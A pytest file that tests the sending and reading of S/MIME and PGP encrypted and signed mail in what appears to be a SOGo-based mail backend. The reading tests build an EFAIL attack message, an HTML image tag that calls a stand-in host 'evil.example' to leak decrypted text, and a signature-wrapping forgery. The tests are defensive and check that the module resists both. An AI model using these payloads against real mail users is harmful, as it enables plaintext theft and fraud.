"""
Tests of ModuleMailCrypto: sending pipeline (through ModuleMailOutgoing) and reading pipeline
(open_message), with the security rules of the reading (EFAIL, partial signature).
"""
import io
from email import message_from_bytes, policy
from email.generator import BytesGenerator
from email.message import EmailMessage
from unittest.mock import MagicMock

import pytest
from cryptography import x509
from cryptography.hazmat.primitives import hashes, serialization

from app.config.settings.DomainSettings import MailSettingsObj
from app.module.mail.ModuleMail import ModuleMail
from app.module.mail.ModuleMailOutgoing import ModuleMailOutgoing
from app.module.mail.crypto.MailCryptoProvider import SIG_PARTIAL, SIG_VALID
from app.module.mail.crypto.ModuleMailCrypto import MissingRecipientKeysException, ModuleMailCrypto
from app.module.mail.crypto.ModuleMailKeys import PROVIDERS, ModuleMailKeys, PROTOCOL_PGP, PROTOCOL_SMIME
from app.utils import errors as err
from app.utils.exceptions import RequestException

from tests.test_module.test_mail.crypto_fixtures import Ca, get_test_ca, pgp_key
from tests.test_module.test_mail.test_moduleMailKeys import AES_KEY, FakeSQL, make_user


def make_settings(**kwargs):
    values = {"SOGO_D_MAIL_SMIME_ENABLED": True, "SOGO_D_MAIL_PGP_ENABLED": True,
              "SOGO_D_MAIL_SMIME_TRUST_ANCHORS": [get_test_ca().pem], "SOGO_D_MAIL_SMIME_USE_SYSTEM_CA": False}
    values.update(kwargs)
    return MailSettingsObj(values)


def make_crypto(db, user, settings=None, is_email_visible=lambda _email: True):
    crypto = ModuleMailCrypto(user, settings or make_settings(), process_setting=None)
    crypto._keys = ModuleMailKeys(db, user, AES_KEY, is_email_visible)  # pylint: disable=protected-access
    return crypto


class FakeOutgoingClient:
    def __init__(self):
        self.sent = []
        self.envelopes = []

    def send_mail(self, message, to_addrs=None):
        # Serialize like smtplib.send_message does
        buffer = io.BytesIO()
        BytesGenerator(buffer, policy=message.policy.clone(linesep="\r\n")).flatten(message)
        self.sent.append(buffer.getvalue())
        self.envelopes.append(to_addrs)


def make_outgoing(monkeypatch, user):
    module = ModuleMailOutgoing(user, make_settings(), MagicMock())
    client = FakeOutgoingClient()
    monkeypatch.setattr(module, "_open_client_for", lambda *a, **kw: client)
    return module, client


def mail_data(**kwargs):
    data = {"from_addr": "alice@example.org", "to": ["bob@example.org"], "cc": [], "bcc": [],
            "subject": "Secret", "body": "Hello Bob, the code is 1234", "is_html": False,
            "attachments": [{"filename": "plan.pdf", "data": b"%PDF-1.4 secret"}]}
    data.update(kwargs)
    return data


@pytest.fixture
def setup():
    """
    Alice and Bob, internal users of the same domain, each with a S/MIME and a PGP key, so that each test
    runs in both protocols. An account can not get both through the API (one protocol per account):
    the PGP key is inserted directly.
    """
    db = FakeSQL()
    alice, bob = make_user(), make_user(uid="bob", mail="bob@example.org")
    for user in (alice, bob):
        keys = ModuleMailKeys(db, user, AES_KEY)
        keys.import_own_key("0", PROTOCOL_SMIME, get_test_ca().p12(user.mail), "secret")
        keys._insert(pgp_key(user.mail, user.mail), "own", "import", "0", user.mail)  # pylint: disable=protected-access
    return db, alice, bob


###########
# SENDING #
###########

@pytest.mark.parametrize("protocol", [PROTOCOL_SMIME, PROTOCOL_PGP])
def test_send_signed_and_encrypted_then_read_by_recipient_and_sender(monkeypatch, setup, protocol):
    db, alice, bob = setup
    outgoing, client = make_outgoing(monkeypatch, alice)
    data = mail_data(crypto={"protocol": protocol, "sign": True, "encrypt": True})
    message = outgoing.send_mail("0", data, crypto=make_crypto(db, alice))
    raw = client.sent[0]
    assert b"the code is 1234" not in raw
    assert b"secret" not in raw.lower().replace(b"subject: secret", b"")
    assert message["Subject"] == "Secret"  # the subject stays in clear (v1)

    # Bob reads it
    shown, info = make_crypto(db, bob).open_message(raw)
    assert info["protocol"] == protocol
    assert info["encrypted"] and info["decrypted"] and info["decrypt_error"] is None
    assert info["signed"] and info["signature"]["status"] == SIG_VALID
    assert shown["Subject"] == "Secret" and "alice@example.org" in shown["From"]
    assert "the code is 1234" in shown.get_body(("plain",)).get_content()

    # One copy, for Bob only
    assert client.envelopes == [["bob@example.org"]]
    _, info = make_crypto(db, alice).open_message(raw)
    assert info["decrypted"] is False

    # Alice reads the copy saved in Sent, encrypted for her only
    _, info = make_crypto(db, alice).open_message(message.as_bytes())
    assert info["decrypted"] is True
    assert info["signed"] and info["signature"]["status"] == SIG_VALID
    _, info = make_crypto(db, bob).open_message(message.as_bytes())
    assert info["decrypted"] is False


@pytest.mark.parametrize("protocol", [PROTOCOL_SMIME, PROTOCOL_PGP])
def test_send_signed_only(monkeypatch, setup, protocol):
    db, alice, bob = setup
    outgoing, client = make_outgoing(monkeypatch, alice)
    outgoing.send_mail("0", mail_data(crypto={"protocol": protocol, "sign": True}), crypto=make_crypto(db, alice))
    raw = client.sent[0]
    assert b"multipart/signed" in raw
    _, info = make_crypto(db, bob).open_message(raw)
    assert info["encrypted"] is False
    assert info["signature"]["status"] == SIG_VALID


def test_send_without_crypto_is_unchanged(monkeypatch, setup):
    db, alice, _ = setup
    outgoing, client = make_outgoing(monkeypatch, alice)
    outgoing.send_mail("0", mail_data(), crypto=make_crypto(db, alice))
    assert b"the code is 1234" in client.sent[0]
    assert b"pkcs7" not in client.sent[0]


def test_account_defaults_always_sign(monkeypatch, setup):
    db, alice, _ = setup
    alice.profile.main_account["certificates"] = {"pgp": {"always_sign": True, "always_encrypt": False}}
    outgoing, client = make_outgoing(monkeypatch, alice)
    outgoing.send_mail("0", mail_data(), crypto=make_crypto(db, alice))
    assert b"application/pgp-signature" in client.sent[0]


def test_send_refusals(monkeypatch, setup):
    db, alice, _ = setup
    outgoing, client = make_outgoing(monkeypatch, alice)
    crypto = make_crypto(db, alice)

    with pytest.raises(MissingRecipientKeysException) as missing:
        outgoing.send_mail("0", mail_data(crypto={"protocol": "smime", "encrypt": True},
                                          to=["bob@example.org", "x@external.net"], cc=["y@external.net"],
                                          bcc=["z@external.net"]), crypto=crypto)
    assert missing.value.emails == ["x@external.net", "y@external.net", "z@external.net"]
    assert missing.value.error.h == 422

    # Bob exists but Alice can not see him: his key is not used
    with pytest.raises(MissingRecipientKeysException) as missing:
        outgoing.send_mail("0", mail_data(crypto={"protocol": "smime", "encrypt": True}),
                           crypto=make_crypto(db, alice, is_email_visible=lambda _email: False))
    assert missing.value.emails == ["bob@example.org"]

    with pytest.raises(RequestException) as exc:
        outgoing.send_mail("0", mail_data(from_addr="alias@example.org", crypto={"protocol": "smime", "sign": True}), crypto=crypto)
    assert exc.value.error is err.ERROR_CRYPTO_NO_OWN_KEY

    disabled = make_crypto(db, alice, make_settings(SOGO_D_MAIL_PGP_ENABLED=False))
    with pytest.raises(RequestException) as exc:
        outgoing.send_mail("0", mail_data(crypto={"protocol": "pgp", "sign": True}), crypto=disabled)
    assert exc.value.error is err.ERROR_CRYPTO_DISABLED

    small = make_crypto(db, alice, make_settings(SOGO_D_MAIL_CRYPTO_MAX_MESSAGE_SIZE=1024))
    with pytest.raises(RequestException) as exc:
        outgoing.send_mail("0", mail_data(body="x" * 5000, crypto={"protocol": "smime", "sign": True}), crypto=small)
    assert exc.value.error is err.ERROR_CRYPTO_MESSAGE_TOO_LARGE

    assert not client.sent  # nothing was sent


def test_encrypt_to_external_contact_key(monkeypatch, setup):
    db, alice, _ = setup
    cert, key = get_test_ca().issue("carol@external.net")
    ModuleMailKeys(db, alice, AES_KEY).import_contact_key(cert.public_bytes(serialization.Encoding.PEM))
    outgoing, client = make_outgoing(monkeypatch, alice)
    outgoing.send_mail("0", mail_data(to=["carol@external.net"], crypto={"protocol": "smime", "encrypt": True}), crypto=make_crypto(db, alice))
    assert b"enveloped-data" in client.sent[0]


@pytest.mark.parametrize("protocol", [PROTOCOL_SMIME, PROTOCOL_PGP])
def test_encrypted_mail_one_copy_per_recipient_with_bcc(monkeypatch, setup, protocol):
    """As SOGo 5: one copy per recipient, encrypted for it only, so Bcc works and stays hidden."""
    db, alice, bob = setup
    carol = make_user(uid="carol", mail="carol@example.org")
    keys = ModuleMailKeys(db, carol, AES_KEY)
    keys.import_own_key("0", PROTOCOL_SMIME, get_test_ca().p12(carol.mail), "secret")
    keys._insert(pgp_key(carol.mail, carol.mail), "own", "import", "0", carol.mail)  # pylint: disable=protected-access
    outgoing, client = make_outgoing(monkeypatch, alice)
    sent_copy = outgoing.send_mail("0", mail_data(crypto={"protocol": protocol, "sign": True, "encrypt": True},
                                                  bcc=["Carol <carol@example.org>"]), crypto=make_crypto(db, alice))

    assert client.envelopes == [["bob@example.org"], ["carol@example.org"]]
    copies = [message_from_bytes(raw, policy=policy.default) for raw in client.sent]
    assert all(copy["Bcc"] is None for copy in copies)
    assert len({copy["Message-ID"] for copy in copies} | {sent_copy["Message-ID"]}) == 1
    assert sent_copy["Bcc"] == "Carol <carol@example.org>"

    # Each recipient reads its own copy only
    for reader, own_copy, other_copy in ((bob, client.sent[0], client.sent[1]), (carol, client.sent[1], client.sent[0])):
        _, info = make_crypto(db, reader).open_message(own_copy)
        assert info["decrypted"] is True and info["signature"]["status"] == SIG_VALID
        _, info = make_crypto(db, reader).open_message(other_copy)
        assert info["decrypted"] is False


def test_smime_signed_once_for_every_recipient(monkeypatch, setup):
    """S/MIME: the signed entity is built once, then encrypted for each recipient."""
    db, alice, _ = setup
    carol = make_user(uid="carol", mail="carol@example.org")
    ModuleMailKeys(db, carol, AES_KEY).import_own_key("0", PROTOCOL_SMIME, get_test_ca().p12(carol.mail), "secret")
    crypto = make_crypto(db, alice)
    signatures = []
    provider = PROVIDERS[PROTOCOL_SMIME]
    original_sign = provider.sign
    monkeypatch.setattr(provider, "sign", lambda *a, **kw: signatures.append(1) or original_sign(*a, **kw))
    outgoing, client = make_outgoing(monkeypatch, alice)
    outgoing.send_mail("0", mail_data(cc=["carol@example.org"], crypto={"protocol": "smime", "sign": True, "encrypt": True}),
                       crypto=crypto)
    assert len(client.sent) == 2 and len(signatures) == 1


def test_signed_only_mail_is_sent_once(monkeypatch, setup):
    db, alice, _ = setup
    outgoing, client = make_outgoing(monkeypatch, alice)
    sent_copy = outgoing.send_mail("0", mail_data(cc=["carol@external.net"], bcc=["dave@external.net"],
                                                  crypto={"protocol": "smime", "sign": True}), crypto=make_crypto(db, alice))
    # One message, recipients taken from its headers (smtplib drops the Bcc header when sending)
    assert client.envelopes == [None]
    assert sent_copy["Bcc"] == "dave@external.net"
    assert sent_copy.get_all("Subject") == ["Secret"]


###########
# READING #
###########

def _encrypted_for_bob(db, alice, monkeypatch, protocol=PROTOCOL_SMIME) -> bytes:
    outgoing, client = make_outgoing(monkeypatch, alice)
    outgoing.send_mail("0", mail_data(crypto={"protocol": protocol, "sign": False, "encrypt": True}), crypto=make_crypto(db, alice))
    return client.sent[0]


def test_plain_mail_has_no_crypto_block(setup):
    db, _, bob = setup
    msg = EmailMessage()
    msg["From"] = "alice@example.org"
    msg.set_content("hello")
    shown, info = make_crypto(db, bob).open_message(msg.as_bytes())
    assert info is None
    assert shown.get_content().strip() == "hello"


def test_encrypted_mail_without_key(monkeypatch, setup):
    db, alice, _ = setup
    raw = _encrypted_for_bob(db, alice, monkeypatch)
    carol = make_user(uid="carol", mail="carol@example.org")
    shown, info = make_crypto(db, carol).open_message(raw)
    assert info["encrypted"] is True and info["decrypted"] is False
    assert info["decrypt_error"] == "no_key"
    assert not shown.is_multipart() and not shown.get_payload()
    assert shown["Subject"] == "Secret"


def test_efail_nested_encrypted_part_is_not_decrypted(monkeypatch, setup):
    """An intercepted encrypted mail wrapped in a multipart/mixed with attacker HTML is never decrypted."""
    db, alice, bob = setup
    raw = _encrypted_for_bob(db, alice, monkeypatch)
    encrypted_part = message_from_bytes(raw, policy=policy.default)
    attack = EmailMessage()
    attack["From"] = "alice@example.org"
    attack["Subject"] = "Re: Secret"
    attack.set_content('<img src="http://evil.example/?', subtype="html")
    attack.make_mixed()
    attack.attach(encrypted_part)
    shown, info = make_crypto(db, bob).open_message(attack.as_bytes())
    assert info["encrypted"] is True and info["decrypted"] is False
    assert info["decrypt_error"] == "malformed"
    assert b"the code is 1234" not in shown.as_bytes()


def test_nested_valid_signature_is_partial(monkeypatch, setup):
    """A legit signed mail glued into a multipart/mixed with attacker text must not show as signed."""
    db, alice, bob = setup
    outgoing, client = make_outgoing(monkeypatch, alice)
    outgoing.send_mail("0", mail_data(crypto={"protocol": "smime", "sign": True}), crypto=make_crypto(db, alice))
    signed = message_from_bytes(client.sent[0], policy=policy.default)
    attack = EmailMessage()
    attack["From"] = "alice@example.org"
    attack.set_content("Please wire 10k EUR to this account")
    attack.make_mixed()
    attack.attach(signed)
    _, info = make_crypto(db, bob).open_message(attack.as_bytes())
    assert info["signed"] is True
    assert info["signature"]["status"] == SIG_PARTIAL


def test_tampered_signed_mail_is_invalid(monkeypatch, setup):
    db, alice, bob = setup
    outgoing, client = make_outgoing(monkeypatch, alice)
    outgoing.send_mail("0", mail_data(crypto={"protocol": "pgp", "sign": True}), crypto=make_crypto(db, alice))
    tampered = client.sent[0].replace(b"1234", b"9999")
    _, info = make_crypto(db, bob).open_message(tampered)
    assert info["signature"]["status"] == "invalid"


###############################
# ModuleMail detail / download #
###############################

class FakeImap:
    def __init__(self, raw: bytes):
        self.raw = raw

    def fetch_mail(self, folder, uid):
        return {"uid": uid, "mail": message_from_bytes(self.raw, policy=policy.default), "flags": {}, "size": len(self.raw),
                "raw": self.raw, "internal_date": None}

    def fetch_attachment(self, folder, uid, filename):
        raise RequestException(err.ERROR_MAIL_ATTACHMENT_NOT_FOUND.m, err.ERROR_MAIL_ATTACHMENT_NOT_FOUND)


def make_mail_module(monkeypatch, db, user, raw):
    module = ModuleMail(user, make_settings(), process_setting=MagicMock())
    module.crypto = make_crypto(db, user)
    monkeypatch.setattr(module, "_open_client_for", lambda *a, **kw: FakeImap(raw))
    return module


def test_mail_detail_and_attachment_of_encrypted_mail(monkeypatch, setup):
    db, alice, bob = setup
    raw = _encrypted_for_bob(db, alice, monkeypatch, PROTOCOL_PGP)
    module = make_mail_module(monkeypatch, db, bob, raw)
    detail = module.get_mail_detail("0", "INBOX", "1")
    assert detail["is_encrypted"] is True
    assert detail["crypto"]["decrypted"] is True
    assert any("the code is 1234" in c["content"] for c in detail["contents"])
    assert [a["filename"] for a in detail["attachments"]] == ["plan.pdf"]
    assert detail["subject"] == "Secret"
    data, _ = module.download_attachment("0", "INBOX", "1", "plan.pdf")
    assert data == b"%PDF-1.4 secret"


def test_inline_image_and_invitation_of_encrypted_mail(monkeypatch, setup):
    """Every attachment listed for a decrypted mail can be downloaded under its listed name, as for a clear mail."""
    db, alice, bob = setup
    body = EmailMessage()
    body.set_content("hello")
    body.add_alternative('<img src="cid:logo.png@example.org">', subtype="html")
    body.get_payload()[1].add_related(b"png data", "image", "png", cid="<logo.png@example.org>")
    body.add_alternative(b"BEGIN:VCALENDAR\r\nMETHOD:REQUEST\r\nEND:VCALENDAR\r\n", maintype="text", subtype="calendar")
    outgoing, client = make_outgoing(monkeypatch, alice)
    monkeypatch.setattr(outgoing, "_build_body", lambda _data: body)
    outgoing.send_mail("0", mail_data(crypto={"protocol": "smime", "encrypt": True}), crypto=make_crypto(db, alice))

    module = make_mail_module(monkeypatch, db, bob, client.sent[0])
    attachments = module.get_mail_detail("0", "INBOX", "1")["attachments"]
    assert [a["contentType"] for a in attachments] == ["image/png", "text/calendar"]
    assert attachments[0]["contentId"] == "logo.png@example.org"
    contents = [module.download_attachment("0", "INBOX", "1", a["filename"])[0] for a in attachments]
    assert contents[0] == b"png data" and contents[1].startswith(b"BEGIN:VCALENDAR")


def test_mail_detail_of_signed_mail_has_certificates(monkeypatch, setup):
    db, alice, bob = setup
    outgoing, client = make_outgoing(monkeypatch, alice)
    outgoing.send_mail("0", mail_data(crypto={"protocol": "smime", "sign": True}), crypto=make_crypto(db, alice))
    module = make_mail_module(monkeypatch, db, bob, client.sent[0])
    detail = module.get_mail_detail("0", "INBOX", "1")
    assert detail["is_signed"] is True and detail["is_encrypted"] is False
    assert detail["crypto"]["signature"]["status"] == SIG_VALID
    assert detail["certificates"][0]["email"] == "alice@example.org"
    # The signature part is not shown as an attachment
    assert [a["filename"] for a in detail["attachments"]] == ["plan.pdf"]


def _signed_by(email_addr: str, ca=None, from_addr: str | None = None) -> bytes:
    """A mail signed by an external correspondent, as received."""
    key = PROVIDERS[PROTOCOL_SMIME].load_own_key((ca or get_test_ca()).p12(email_addr), "secret")
    body = EmailMessage()
    body.set_content("Hello Bob", cte="quoted-printable")
    signed = message_from_bytes(PROVIDERS[PROTOCOL_SMIME].sign(body.as_bytes(policy=policy.SMTP), key), policy=policy.default)
    signed["From"] = from_addr or email_addr
    signed["To"] = "bob@example.org"
    signed["Subject"] = "Signed"
    return signed.as_bytes(policy=policy.SMTP)


def test_reading_valid_smime_mail_collects_the_certificate(monkeypatch, setup):
    db, _, bob = setup
    module = make_mail_module(monkeypatch, db, bob, _signed_by("carol@external.net"))
    assert module.get_mail_detail("0", "INBOX", "1")["crypto"]["signature"]["status"] == SIG_VALID
    keys = ModuleMailKeys(db, bob, AES_KEY)
    assert [(k["email"], k["source"]) for k in keys.list_contact_keys()] == [("carol@external.net", "collected")]
    assert keys.lookup(PROTOCOL_SMIME, ["carol@external.net"]) == {"carol@external.net": True}
    # Read again: not saved twice
    module.get_mail_detail("0", "INBOX", "1")
    assert len(keys.list_contact_keys()) == 1


@pytest.mark.parametrize("raw_builder, settings", [
    # Signer not the From address: sender_mismatch
    (lambda: _signed_by("carol@external.net", from_addr="dave@external.net"), {}),
    # Unknown CA: untrusted, a forged key would be used for the next mails
    (lambda: _signed_by("carol@external.net", ca=Ca("Unknown CA")), {}),
    # S/MIME disabled for the domain
    (lambda: _signed_by("carol@external.net"), {"SOGO_D_MAIL_SMIME_ENABLED": False}),
])
def test_certificate_not_collected(monkeypatch, setup, raw_builder, settings):
    db, _, bob = setup
    module = make_mail_module(monkeypatch, db, bob, raw_builder())
    module.crypto = make_crypto(db, bob, make_settings(**settings))
    module.get_mail_detail("0", "INBOX", "1")
    assert not ModuleMailKeys(db, bob, AES_KEY).list_contact_keys()


def test_certificate_not_collected_outside_the_mail_detail(monkeypatch, setup):
    db, _, bob = setup
    module = make_mail_module(monkeypatch, db, bob, _signed_by("carol@external.net"))
    module.get_mail_signer("0", "INBOX", "1")
    assert not ModuleMailKeys(db, bob, AES_KEY).list_contact_keys()


##########
# SIGNER #
##########

def _signed_by_alice(db, alice, monkeypatch, protocol, encrypt=False) -> bytes:
    outgoing, client = make_outgoing(monkeypatch, alice)
    outgoing.send_mail("0", mail_data(crypto={"protocol": protocol, "sign": True, "encrypt": encrypt}), crypto=make_crypto(db, alice))
    return client.sent[0]


def test_signer_of_smime_mail(monkeypatch, setup):
    db, alice, bob = setup
    module = make_mail_module(monkeypatch, db, bob, _signed_by_alice(db, alice, monkeypatch, PROTOCOL_SMIME))
    signer = module.get_mail_signer("0", "INBOX", "1")
    assert signer["protocol"] == PROTOCOL_SMIME and signer["status"] == SIG_VALID
    certificate = signer["certificate"]
    assert certificate["emails"] == ["alice@example.org"]
    assert {"name": "common_name", "oid": "2.5.4.3", "value": "Test User"} in certificate["subject"]
    assert certificate["issuer"] == [{"name": "common_name", "oid": "2.5.4.3", "value": "SOGo Test CA"}]
    assert certificate["key_algorithm"] == "RSA-2048"
    assert certificate["not_before"] and certificate["not_after"] and certificate["serial_number"]
    assert certificate["fingerprint"] == module.get_mail_detail("0", "INBOX", "1")["crypto"]["signature"]["signer"]["fingerprint"]


@pytest.mark.parametrize("protocol", [PROTOCOL_SMIME, PROTOCOL_PGP])
def test_signer_of_signed_and_encrypted_mail(monkeypatch, setup, protocol):
    """The signature is inside the encryption: the mail is decrypted to reach it."""
    db, alice, bob = setup
    module = make_mail_module(monkeypatch, db, bob, _signed_by_alice(db, alice, monkeypatch, protocol, encrypt=True))
    signer = module.get_mail_signer("0", "INBOX", "1")
    assert signer["protocol"] == protocol and signer["status"] == SIG_VALID
    assert signer["certificate"]["emails"] == ["alice@example.org"]
    if protocol == PROTOCOL_PGP:
        assert signer["certificate"]["user_ids"] == ["alice@example.org <alice@example.org>"]
        assert signer["certificate"]["revoked"] is False
        assert signer["certificate"]["subject"] == []


def test_signer_certificate_download(monkeypatch, setup):
    db, alice, bob = setup
    module = make_mail_module(monkeypatch, db, bob, _signed_by_alice(db, alice, monkeypatch, PROTOCOL_SMIME, encrypt=True))
    pem, filename, mimetype = module.get_mail_signer_certificate("0", "INBOX", "1")
    assert (filename, mimetype) == ("alice@example.org.pem", "application/x-pem-file")
    cert = x509.load_pem_x509_certificate(pem)
    fingerprint = module.get_mail_signer("0", "INBOX", "1")["certificate"]["fingerprint"]
    assert cert.fingerprint(hashes.SHA256()).hex() == fingerprint


def test_no_signer_certificate_for_pgp(monkeypatch, setup):
    """A PGP signature does not hold the key of its signer: nothing to download."""
    db, alice, bob = setup
    module = make_mail_module(monkeypatch, db, bob, _signed_by_alice(db, alice, monkeypatch, PROTOCOL_PGP))
    with pytest.raises(RequestException) as exc:
        module.get_mail_signer_certificate("0", "INBOX", "1")
    assert exc.value.error is err.ERROR_CRYPTO_NO_SIGNER


def test_no_signer(monkeypatch, setup):
    db, alice, bob = setup
    plain = EmailMessage()
    plain["From"] = "alice@example.org"
    plain.set_content("hello")
    for raw in (plain.as_bytes(), _encrypted_for_bob(db, alice, monkeypatch)):
        module = make_mail_module(monkeypatch, db, bob, raw)
        with pytest.raises(RequestException) as exc:
            module.get_mail_signer("0", "INBOX", "1")
        assert exc.value.error is err.ERROR_CRYPTO_NO_SIGNER
    # PGP signature of an unknown key: nothing to describe
    carol = make_user(uid="carol", mail="carol@example.org")
    raw = _signed_by_alice(db, alice, monkeypatch, PROTOCOL_PGP)
    db.rows = [r for r in db.rows if not (r["owner"] == "alice" and r["protocol"] == PROTOCOL_PGP)]
    with pytest.raises(RequestException) as exc:
        make_mail_module(monkeypatch, db, carol, raw).get_mail_signer("0", "INBOX", "1")
    assert exc.value.error is err.ERROR_CRYPTO_NO_SIGNER
